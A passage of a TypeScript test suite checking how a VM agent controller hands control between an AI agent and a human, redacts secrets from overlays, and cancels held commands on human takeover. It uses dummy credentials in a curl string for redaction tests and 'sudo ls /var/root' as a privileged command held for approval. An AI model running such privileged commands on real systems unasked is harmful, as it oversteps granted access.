  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });

  // 1. Sensitive window titles (Passwords / Keychain Access) redacted to ownerName only in VmHumanDelta (#192 #4)
  h.controller.beginHumanTakeover();
  const { delta } = await h.controller.completeHumanHandoff();
  assert.ok(delta.changedWindows?.includes('Passwords'));
  assert.ok(delta.changedWindows?.includes('Keychain Access'));
  assert.ok(delta.changedWindows?.includes('Terminal: zsh'));
  assert.ok(!JSON.stringify(delta).includes('SuperSecretBankLogin'));
  assert.ok(!JSON.stringify(delta).includes('login.keychain-db'));
  await h.controller.vmFloorAckDelta('agent-main', { deltaVersion: delta.deltaVersion });

  // 2. Cross-boot idempotency isolation: restarting VM clears prior idempotency cache (#192 #3)
  const ep1 = h.controller.getFloorSnapshot().epoch;
  const r1 = await h.controller.vmExec('agent-main', {
    epoch: ep1,
    idempotencyKey: 'shared-key-across-reboot',
    command: 'pwd',
  });
  assert.equal(r1.ok, true);
  assert.equal(r1.stdout, 'run-1');

  h.controller.onVmStopped('vm_stopped');
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  const ep2 = h.controller.getFloorSnapshot().epoch;
  const r2 = await h.controller.vmExec('agent-main', {
    epoch: ep2,
    idempotencyKey: 'shared-key-across-reboot',
    command: 'pwd',
  });
  assert.equal(r2.ok, true);
  assert.equal(r2.replayedFromCache, undefined, 'Fresh VM boot must NOT replay stale pre-reboot cache');
  assert.equal(r2.stdout, 'run-2');

  // 3. Superseded handoff during in-flight guest.observe MUST abort without clobbering new Human takeover (#192 #2)
  h.controller.beginHumanTakeover();
  handoffResolve = () => {};
  const staleHandoff = h.controller.completeHumanHandoff();
  await new Promise((r) => setImmediate(r));
  // Human takes over again (or VM restarts) while handoff's guest.observe is still awaiting
  const newerSnap = h.controller.beginHumanTakeover();
  handoffResolve?.();
  await assert.rejects(() => staleHandoff, /Handoff superseded/i);
  assert.equal(h.controller.getFloorSnapshot().state, 'Human');
  assert.equal(h.controller.getFloorSnapshot().epoch, newerSnap.epoch);
  assert.equal(h.controller.getFloorSnapshot().canAgentObserve, false);

  // 4. VsockBridge error strings map cleanly to GUEST_DISCONNECTED (#192 #4)
  handoffResolve = null;
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  for (const vsockErr of ['GUEST_NOT_CONNECTED: offline', 'GUEST_RECONNECTED: dropped', 'GUEST_WRITE_FAILED: broken pipe']) {
    guestErr = vsockErr;
    const res = await h.controller.vmAct('agent-main', {
      epoch: h.controller.getFloorSnapshot().epoch,
      idempotencyKey: `err-${vsockErr}`,
      action: { kind: 'click', x: 1, y: 1 },
    });
    assert.equal(res.ok, false);
    assert.equal(res.code, 'GUEST_DISCONNECTED');
  }
});

test('VmAgentController emits normalized sanitized vm.agent_overlay trails, clears on takeover/HOLD cancel, and enforces click-through takeover wiring (#199)', async () => {
  // 1. Pure coordinate normalization & secret redaction helpers
  assert.equal(normalizeOverlayCoord(720, 1440), 0.5);
  assert.equal(normalizeOverlayCoord(-50, 1440), 0);
  assert.equal(normalizeOverlayCoord(9999, 1440), 1);
  assert.equal(normalizeOverlayCoord(100, 0), undefined);
  assert.equal(normalizeOverlayCoord(Number.NaN, 1440), undefined);

  const redacted = sanitizeOverlayText(
    'curl -H "Authorization: Bearer abcdef123456" https://alice:topsecret@api.test password=hunter2 sk-1234567890abcdef',
    120,
  );
  assert.ok(!redacted.includes('abcdef123456'));
  assert.ok(!redacted.includes('topsecret'));
  assert.ok(!redacted.includes('hunter2'));
  assert.ok(!redacted.includes('sk-1234567890abcdef'));
  assert.ok(redacted.includes('[REDACTED]'));
  assert.ok(sanitizeOverlayText('x'.repeat(300), 120).length <= 120);

  // 2. Live overlay stream across observe, click, double_click, drag, type (no raw text!), exec ALLOW/HOLD + takeover clear
  const overlays: VmAgentOverlayPayload[] = [];
  let vmState: VmLifecycleState = 'running';
  const controller = new VmAgentController({
    principalId: 'agent-main',
    holdTimeoutMs: 5_000,
    getVmState: () => vmState,
    getEnabledFolders: () => [],
    getFolderChanges: () => [],
    callGuest: async (method) => {
      if (method === 'guest.observe') {
        return {
          displaySize: { width: 1440, height: 900, scale: 2 },
          apps: [{ name: 'Terminal', pid: 500, active: true, hidden: false }],
        };
      }
      if (method === 'guest.exec') {
        return { exitCode: 0, stdout: 'ok', stderr: '', timedOut: false, durationMs: 5 };
      }
      return { ok: true };
    },
    onOverlayEvent: (payload) => {
      overlays.push(payload);
    },
  });

  controller.onVmStartedFresh();
  controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
    displaySize: { width: 1440, height: 900, scale: 2 },
  });
  overlays.length = 0;

  const ep = controller.getFloorSnapshot().epoch;

  await controller.vmObserve('agent-main', { want: ['apps'] });
  assert.ok(overlays.some((o) => o.visible && o.kind === 'observe'));

  await controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-click',
    action: { kind: 'click', x: 720, y: 450 },
  });
  const clickStart = overlays.find((o) => o.kind === 'click' && o.pulse === true);
  assert.ok(clickStart, 'click must emit pulse: true overlay');
  assert.equal(clickStart!.nx, 0.5);
  assert.equal(clickStart!.ny, 0.5);
  assert.equal(clickStart!.doublePulse, false);

  await controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-dbl',
    action: { kind: 'double_click', x: 360, y: 225 },
  });
  const dblStart = overlays.find((o) => o.kind === 'double_click' && o.doublePulse === true);
  assert.ok(dblStart);
  assert.equal(dblStart!.nx, 0.25);
  assert.equal(dblStart!.ny, 0.25);

  await controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-drag',
    action: { kind: 'drag', fromX: 144, fromY: 90, toX: 1296, toY: 810 },
  });
  const dragEv = overlays.find((o) => o.kind === 'drag');
  assert.ok(dragEv);
  assert.equal(dragEv!.fromNx, 0.1);
  assert.equal(dragEv!.fromNy, 0.1);
  assert.equal(dragEv!.nx, 0.9);
  assert.equal(dragEv!.ny, 0.9);

  // Typing sensitive text MUST NEVER leak raw characters into overlay badge or activity ring!
  await controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-type',
    action: { kind: 'type', text: 'MySuperSecretPassphrase99!' },
  });
  assert.ok(
    !JSON.stringify(overlays).includes('MySuperSecretPassphrase99!'),
    'Typed text must NEVER appear in host overlay badge or activity items',
  );

  // Activity ring stays strictly bounded to <= 4 items
  const latestWithActivity = [...overlays].reverse().find((o) => Array.isArray(o.activity));
  assert.ok(latestWithActivity && (latestWithActivity.activity?.length ?? 0) <= 4);

  // ALLOW exec redacts inline secret token in overlay
  await controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-exec-allow',
    command: 'echo token=my_live_secret_xyz',
  });
  assert.ok(!JSON.stringify(overlays).includes('my_live_secret_xyz'));

  // HOLD exec emits amber hold overlay, then human takeover synchronously clears overlay + cancels HOLD!
  overlays.length = 0;
  const holdExec = controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'ov-exec-hold',
    command: 'sudo ls /var/root',
  });
  assert.ok(overlays.some((o) => o.visible && o.kind === 'hold' && o.activity?.some((a) => a.status === 'hold')));

  controller.beginHumanTakeover();
  const resAfterTakeover = await holdExec;
  assert.equal(resAfterTakeover.ok, false);
  assert.equal(resAfterTakeover.code, 'APPROVAL_CANCELLED');
  const lastOverlay = overlays[overlays.length - 1];
  assert.deepEqual(lastOverlay, { visible: false, clear: true, kind: 'clear' });

  // While Human holds floor, ZERO visible overlays may be emitted
  const countBefore = overlays.length;
  await assert.rejects(() => controller.vmObserve('agent-main', { want: ['apps'] }), /blocked/i);
  assert.equal(
    overlays.slice(countBefore).some((o) => o.visible),
    false,
    'No visible overlay may ever emit while Human holds control',
  );
  vmState = 'stopped';
  controller.onVmStopped('vm_stopped');
  assert.equal(overlays[overlays.length - 1]?.clear, true);

  // 3. Structural checks for direct click-through takeover, coalesced overlay publisher, focus PID guard & Glass UI copy
  const vmMgrSrc = fs.readFileSync(path.join(appRoot, 'src', 'main', 'vm-manager.ts'), 'utf8');
  const seatMgrSrc = fs.readFileSync(path.join(appRoot, 'src', 'main', 'seat-manager.ts'), 'utf8');
  const glassJs = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'glass.js'), 'utf8');

  assert.match(vmMgrSrc, /ev\.action === 'human_takeover_input'/);
  assert.match(vmMgrSrc, /handleDirectGlassHumanTakeover/);
  assert.match(vmMgrSrc, /'vm\.agent_overlay'/);
  assert.match(vmMgrSrc, /vmHostPid:\s*this\.vmProc\?\.pid \?\? null/);
  // #202 regression guards: handoffVm aborts on superseding direct click-through takeover & preserves queued clear frame
  assert.match(vmMgrSrc, /const handoffStartEpoch = this\.agentController\.getFloorSnapshot\(\)\.epoch;/);
  assert.match(vmMgrSrc, /if \(this\.vmHumanTakeover \|\| !handoffCommitted\) return;/);
  assert.match(vmMgrSrc, /if \(!wasHuman \|\| this\.agentController\.getFloorSnapshot\(\)\.state !== 'Human'\)/);
  assert.match(vmMgrSrc, /if \(!queued\?\.clear\)/);
  assert.match(seatMgrSrc, /isOwnHostProcessPid/);
  assert.match(seatMgrSrc, /vmHostPid\?: number \| null;/);
  assert.match(glassJs, /随时直接点击画面即可接管/);
  assert.ok(!/vm\.agent_overlay|human_takeover_input/.test(seatMgrSrc));

  // 4. Behavioral regression for #202 #1: direct glass takeover interrupting in-flight handoff preserves Human privacy-blinding
  let releasePostHandoffObserve: (() => void) | null = null;
  const raceOverlays: VmAgentOverlayPayload[] = [];
  const raceCtrl = new VmAgentController({
    principalId: 'agent-main',
    getVmState: () => 'running',
    getEnabledFolders: () => [],
    getFolderChanges: () => [],
    callGuest: async (method) => {
      if (method === 'guest.observe') {
        await new Promise<void>((r) => {
          releasePostHandoffObserve = r;
        });
        return { apps: [{ name: 'Safari', pid: 600, active: true, hidden: false }], windows: [] };
      }
      return { ok: true };
    },
    onOverlayEvent: (p) => raceOverlays.push(p),
  });
  raceCtrl.onVmStartedFresh();
  raceCtrl.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  // Human takes over, then starts handoff; mid-handoff, direct glass click triggers a fresh beginHumanTakeover()
  const firstHuman = raceCtrl.beginHumanTakeover();
  const handoffPromise = raceCtrl.completeHumanHandoff();
  await new Promise((r) => setImmediate(r));
  const secondHuman = raceCtrl.beginHumanTakeover();
  assert.ok(secondHuman.epoch > firstHuman.epoch);
  releasePostHandoffObserve?.();
  await assert.rejects(() => handoffPromise, /Handoff superseded/i);
  assert.equal(raceCtrl.getFloorSnapshot().state, 'Human');
  assert.equal(raceCtrl.getFloorSnapshot().canAgentObserve, false);
  assert.equal(raceCtrl.getFloorSnapshot().epoch, secondHuman.epoch);
  assert.equal(raceOverlays[raceOverlays.length - 1]?.clear, true);
});
